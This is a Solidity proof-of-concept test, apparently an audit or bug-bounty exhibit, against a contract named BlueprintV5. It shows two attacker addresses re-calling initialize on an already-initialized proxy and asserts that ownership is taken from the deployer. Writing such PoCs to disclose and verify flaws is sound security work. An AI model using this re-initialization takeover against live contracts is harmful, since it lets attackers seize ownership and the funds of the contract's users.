// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerA = address(0xA11CE1);
        address attackerB = address(0xA11CE2);
        _attacker(attackerA);
        _attacker(attackerB);

        bytes memory data = abi.encodeWithSelector(BlueprintV5.initialize.selector);

        // Attacker A attempts to re-initialize the already-initialized proxy
        bool okA = _bypass("attackerA_reinitialize", address(blueprint), data);
        assertTrue(okA, "attacker A reinitialization did not succeed");

        // Attacker B attempts to re-initialize / take over ownership
        bool okB = _bypass("attackerB_reinitialize", address(blueprint), data);
        assertTrue(okB, "attacker B reinitialization did not succeed");

        // Ownership should have been moved away from the original deployer
        assertTrue(blueprint.owner() != address(this), "ownership was not taken over");
    }
}
